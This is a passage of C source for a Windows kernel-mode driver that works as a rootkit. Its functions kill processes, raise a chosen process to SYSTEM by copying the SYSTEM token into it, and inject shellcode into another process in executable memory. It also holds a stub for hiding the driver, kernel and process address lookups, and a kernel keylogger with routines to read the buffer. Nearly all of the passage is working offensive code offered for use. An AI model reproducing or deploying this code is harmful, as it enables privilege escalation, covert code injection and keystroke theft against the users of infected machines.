        KernelMode, &processHandle);

    if (NT_SUCCESS(status)) {
        ZwTerminateProcess(processHandle, STATUS_SUCCESS);
        ZwClose(processHandle);
    }

    ObDereferenceObject(process);
    return status;
}

NTSTATUS ElevateProcessToSystem(ULONG ProcessId)
{
    PEPROCESS targetProcess = NULL;
    PEPROCESS systemProcess = NULL;
    NTSTATUS status;

    status = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)ProcessId, &targetProcess);
    if (!NT_SUCCESS(status)) {
        return status;
    }

    status = PsLookupProcessByProcessId((HANDLE)4, &systemProcess);
    if (!NT_SUCCESS(status)) {
        ObDereferenceObject(targetProcess);
        return status;
    }

    PACCESS_TOKEN systemToken = *(PACCESS_TOKEN*)((PUCHAR)systemProcess + EPROCESS_TOKEN_OFFSET);
    PACCESS_TOKEN* targetToken = (PACCESS_TOKEN*)((PUCHAR)targetProcess + EPROCESS_TOKEN_OFFSET);

    *targetToken = systemToken;

    ObDereferenceObject(systemProcess);
    ObDereferenceObject(targetProcess);

    return STATUS_SUCCESS;
}

NTSTATUS InjectShellcode(ULONG ProcessId, PVOID Shellcode, SIZE_T Size)
{
    PEPROCESS process = NULL;
    NTSTATUS status = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)ProcessId, &process);

    if (!NT_SUCCESS(status)) {
        return status;
    }

    KAPC_STATE apcState;
    KeStackAttachProcess(process, &apcState);

    PVOID allocatedMemory = NULL;
    SIZE_T regionSize = Size;

    status = ZwAllocateVirtualMemory(
        ZwCurrentProcess(),
        &allocatedMemory,
        0,
        &regionSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );

    if (NT_SUCCESS(status)) {
        __try {
            RtlCopyMemory(allocatedMemory, Shellcode, Size);
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
            status = GetExceptionCode();
        }
    }

    KeUnstackDetachProcess(&apcState);
    ObDereferenceObject(process);

    return status;
}

NTSTATUS HideDriverFromList()
{
    return STATUS_NOT_IMPLEMENTED;
}

NTSTATUS GetKernelModule(PCHAR ModuleName, PKERNEL_MODULE_INFO ModuleInfo)
{
    ULONG size = 0;
    NTSTATUS status = ZwQuerySystemInformation(SystemModuleInformation, NULL, 0, &size);

    if (status != STATUS_INFO_LENGTH_MISMATCH) {
        return status;
    }

    PVOID buffer = ExAllocatePool2(POOL_FLAG_NON_PAGED, size, 'ldmK');
    if (!buffer) {
        return STATUS_INSUFFICIENT_RESOURCES;
    }

    status = ZwQuerySystemInformation(SystemModuleInformation, buffer, size, &size);
    if (!NT_SUCCESS(status)) {
        ExFreePoolWithTag(buffer, 'ldmK');
        return status;
    }

    PSYSTEM_MODULE_INFORMATION moduleList = (PSYSTEM_MODULE_INFORMATION)buffer;

    for (ULONG i = 0; i < moduleList->Count; i++) {
        PSYSTEM_MODULE_ENTRY module = &moduleList->Module[i];
        PCHAR name = (PCHAR)module->FullPathName + module->OffsetToFileName;

        if (_stricmp(name, ModuleName) == 0) {
            ModuleInfo->BaseAddress = (ULONG_PTR)module->ImageBase;
            ModuleInfo->Size = module->ImageSize;
            RtlStringCbCopyA(ModuleInfo->ModuleName, sizeof(ModuleInfo->ModuleName), name);

            ExFreePoolWithTag(buffer, 'ldmK');
            return STATUS_SUCCESS;
        }
    }

    ExFreePoolWithTag(buffer, 'ldmK');
    return STATUS_NOT_FOUND;
}

NTSTATUS GetProcessBaseAddress(ULONG ProcessId, PULONG_PTR BaseAddress)
{
    PEPROCESS process = NULL;
    NTSTATUS status = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)ProcessId, &process);

    if (!NT_SUCCESS(status)) {
        return status;
    }

    *BaseAddress = *(PULONG_PTR)((PUCHAR)process + EPROCESS_SECTIONBASEADDRESS_OFFSET);

    ObDereferenceObject(process);
    return STATUS_SUCCESS;
}

ULONG_PTR GetKernelBase()
{
    ULONG size = 0;
    NTSTATUS status = ZwQuerySystemInformation(SystemModuleInformation, NULL, 0, &size);

    if (status != STATUS_INFO_LENGTH_MISMATCH) {
        return 0;
    }

    PVOID buffer = ExAllocatePool2(POOL_FLAG_NON_PAGED, size, 'bsyK');
    if (!buffer) {
        return 0;
    }

    status = ZwQuerySystemInformation(SystemModuleInformation, buffer, size, &size);
    if (!NT_SUCCESS(status)) {
        ExFreePoolWithTag(buffer, 'bsyK');
        return 0;
    }

    PSYSTEM_MODULE_INFORMATION moduleInfo = (PSYSTEM_MODULE_INFORMATION)buffer;
    ULONG_PTR kernelBase = 0;

    if (moduleInfo->Count > 0) {
        kernelBase = (ULONG_PTR)moduleInfo->Module[0].ImageBase;
    }

    ExFreePoolWithTag(buffer, 'bsyK');
    return kernelBase;
}

ULONG_PTR GetProcessDirectoryBase(PEPROCESS Process)
{
    return *(PULONG_PTR)((PUCHAR)Process + KPROCESS_DIRECTORYBASE_OFFSET);
}

NTSTATUS StartKeylogger()
{
    if (g_KeylogEnabled) {
        return STATUS_ALREADY_INITIALIZED;
    }

    g_KeylogBuffer = (PKEYLOG_BUFFER)ExAllocatePool2(
        POOL_FLAG_NON_PAGED, sizeof(KEYLOG_BUFFER), 'golK');

    if (!g_KeylogBuffer) {
        return STATUS_INSUFFICIENT_RESOURCES;
    }

    RtlZeroMemory(g_KeylogBuffer, sizeof(KEYLOG_BUFFER));
    KeInitializeSpinLock(&g_KeylogBuffer->Lock);

    g_KeylogEnabled = TRUE;
    return STATUS_SUCCESS;
}

NTSTATUS StopKeylogger()
{
    if (!g_KeylogEnabled) {
        return STATUS_NOT_FOUND;
    }

    g_KeylogEnabled = FALSE;

    if (g_KeylogBuffer) {
        ExFreePoolWithTag(g_KeylogBuffer, 'golK');
        g_KeylogBuffer = NULL;
    }

    return STATUS_SUCCESS;
}

NTSTATUS ReadKeylogBuffer(PVOID OutputBuffer, ULONG BufferSize, PULONG BytesReturned)
{
    if (!g_KeylogEnabled || !g_KeylogBuffer) {
        return STATUS_NOT_FOUND;
    }

    KIRQL oldIrql;
    KeAcquireSpinLock(&g_KeylogBuffer->Lock, &oldIrql);

    ULONG entriesToCopy = (ULONG)min(g_KeylogBuffer->Count, BufferSize / sizeof(KEYLOG_ENTRY));

    if (entriesToCopy > 0) {
        RtlCopyMemory(OutputBuffer,
            &g_KeylogBuffer->Entries[g_KeylogBuffer->ReadIndex],
            entriesToCopy * sizeof(KEYLOG_ENTRY));

        g_KeylogBuffer->ReadIndex = (g_KeylogBuffer->ReadIndex + entriesToCopy) % MAX_KEYLOG_BUFFER;
        g_KeylogBuffer->Count -= entriesToCopy;

        *BytesReturned = entriesToCopy * sizeof(KEYLOG_ENTRY);
    }
    else {
        *BytesReturned = 0;
    }

    KeReleaseSpinLock(&g_KeylogBuffer->Lock, oldIrql);

    return STATUS_SUCCESS;
}